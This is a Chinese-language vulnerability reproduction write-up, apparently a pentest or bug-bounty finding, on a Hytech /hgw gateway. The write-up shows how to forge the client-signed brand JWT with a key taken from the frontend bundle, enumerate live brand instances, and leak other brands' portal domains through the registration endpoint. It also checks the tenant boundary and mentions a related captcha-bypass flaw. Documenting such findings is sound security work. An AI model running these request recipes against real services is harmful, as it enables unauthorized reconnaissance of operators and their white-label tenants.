# Hytech /hgw 网关 x-sign `b` 品牌路由：实例存在性 oracle + 跨品牌门户域泄露

> 字段名说明：本条材料由自动脱敏流程产出，正文里出现的异常字段名（如 `x-soucommand execution validation`）是脱敏产物，实际就是前端构造的 HS256 JWT 请求头（同族条目里记作 `x-source`/`x-sign`）。回显中的 `xSignBrand[AU]tokenBrand[STAR]` 可反证头名。复现时以目标前端主包里设置该 header 的常量与报错文案为准。

## 0. 机制

- 网关 `/hgw` 按请求头 JWT 里的 `b`（brand 代码）选择后端实例（auth-server / user-api 各自按 brand 布点）。
- `b` 完全客户端可控，服务端只验 JWT 签名（签名密钥来自前端公开 bundle）。
- 因此产生三件事：
  1. **实例存在性 oracle**：活 brand 返回业务码 200，死 brand 返回 503 `Unable to find instance for auth-server`。
  2. **品牌→站点域映射泄露**：活实例的注册接口把该品牌真实门户域回填进 `data.redirectUrl`。
  3. **身份边界仍然成立**：xtoken 里带 tokenBrand，与 `b` 不一致即硬拒，说明这不是越权访问。

影响面：非预期的品牌/租户关系与实例存在性泄露（可用于白标关系测绘、其他品牌门户定向）；不涉及跨租户数据读取。

## 1. 前置条件

- 目标：`https://<user-center-host>/hgw/...`（`auth-api`、`user-api` 前缀）
- 无需任何账号 / Cookie / 验证码
- `x-sign`（或该构建对应头名）：HS256 JWT，payload 形如
  ```json
  {"iss":"pc","ct":<当前毫秒>,"b":"<brand>","iat":<当前秒>}
  ```
  密钥是前端公开常量（64 hex），**每次构建都会变**：抓首页 → 从主 bundle（`/static/js/index.<hash>.js` 等）grep 出调用点与密钥常量，不要写死。
- 请求头：`x-response-format: pc`，可选 `Origin`/`Referer`
- **必须直连**：`curl --noproxy '*'` / `requests trust_env=False`。本类目标前置 CDN/边缘，走本地 mitmproxy 会出现 SSL EOF 或拿到代理页 → 假阴性。
- 建议 `--http2` 或 `--http1.1` 固定一种，避免边缘协议协商抖动干扰判定。

## 2. Step 1 — 实例存在性 oracle（零凭据，最关键的判据）

```
GET /hgw/auth-api/api/sliderChecker/passed?data=abc123 HTTP/1.1
Host: <user-center-host>
x-sign: <本条 b="AU" 的 JWT>
x-response-format: pc
```
```json
HTTP 200 {"code":200,"data":"SUCCESS"}
```

把同一个 JWT 里的 `b` 改成候选品牌（例：`ST`），其余完全不变：
```json
HTTP 200 {"code":503,"msg":"Unable to find instance for auth-server"}
```

判定：
| 回显 | 含义 |
|---|---|
| `{"code":200,"data":"SUCCESS"}` | 该 brand 对应一个**真实存在**的后端实例 |
| `{"code":503,"msg":"Unable to find instance for ..."}` | 该 brand 无实例（oracle 的阴性侧） |

要点：`data=abc123` 是无意义值——这个接口本身的服务端校验有缺陷（见同库滑片验证绕过条目），所以 200 只代表「请求到达了活实例」，正好当成探针。两个 brand **必须同一轮、同一出口**跑，避免把 CDN 抖动当成实例差异。

## 3. Step 2 — 用注册链路读出该实例的品牌门户域

对活实例 `b`：

```bash
# 3.1 取合法注册密文（前端 AES，用公开键离线构造亦可）
POST /hgw/user-api/bsn/registration/encryptText
x-sign: <b="AU">
{"userPassword":"<pwd>","country":"Australia","brand":"VFX","createDemo":false,
 "email":"<一次性邮箱>","encrtType":1,"registerMode":"cp","websiteId":"ST_TG",
 "firstLanguage":"en","regulator":"VFSC","inviteCode":"","apiTag":2,
 "emailVerificationCode":"<真实验证码>"}
→ {"code":200,"data":"<URL 编码的密文>"}

# 3.2 用密文原文提交注册（注意 Content-Type: text/plain）
POST /hgw/user-api/bsn/registration/register
x-sign: <b="AU">
Content-Type: text/plain

<上一步 data 原文>
```
```json
{"code":1010100048,
 "msg":"...not available in your country or region...",
 "data":{"redirectUrl":"https://secure.<另一品牌>.com/error?code=1010100048"}}
```

`country=Vanuatu` 换一个业务码（如 `1010100033`），`redirectUrl` 指向**同一个域**。

判定：`data.redirectUrl` 的 host 就是该 brand 真实对外站点域。它与主站品牌不同 → 说明同一网关背后挂着另一家经纪商品牌，非预期泄露了品牌—域名关系。

## 4. Step 3 — 边界对照（决定定级，不能省）

```
POST /hgw/user-api/bsn/login/getUserInfo
x-sign: <b="AU">
xtoken: <自有 STAR 账号的 xtoken>
```
```json
{"code":401,
 "msg":"xtoken is invalid! brand not match! , xSignBrand[AU]tokenBrand[STAR]"}
```

再用 A 品牌（STAR）的账号密码在 `b="AU"` 下登录：
```json
{"code":1001003004,"msg":"Wrong username or password"}
```

两条都成立 → **独立用户库 + brand 强一致性校验**，说明第 3 步只是「品牌/站点域信息泄露」，不是跨租户数据读取，不应按越权定级。

## 5. 扩展确认（可选，用于坐实「独立租户」而非同一库）

- 独立用户库：A 品牌账号在 `b` 下登录回 `1001003004 Wrong username or password`。
- 独立 regulator 枚举：该实例注册表单/接口只接受其自身监管实体集合（实测仅 VFSC），与主站不同。
- 若还能拿到该实例的公开配置/首页，比对 `websiteId`、`apiTag` 差异，可进一步佐证实例隔离。

## 6. 常见失败原因

| 现象 | 原因 |
|---|---|
| TLS EOF / 代理页 | 走了本地或平台代理；必须 `--noproxy '*'` |
| 所有 brand 都 503 | JWT 的 `ct`/`iat` 过期、secret 取自旧构建、或 `iss` 不是 `pc` |
| 目标 brand 报 503 但前端能用 | brand 码大小写/格式不同（`AU` ≠ `au`），以 bundle 里的枚举为准 |
| register 回 400/参数错误 | 必须 `Content-Type: text/plain` + 密文原文；JSON 体不识别 |
| 回 401 brand not match | 正常现象，说明带错了 xtoken 的品牌；本条本来就不靠会话 |
| 业务码与本文不同 | 服务端按 country/regulator 细分，重点看 `data.redirectUrl` 的 host 而不是 code |
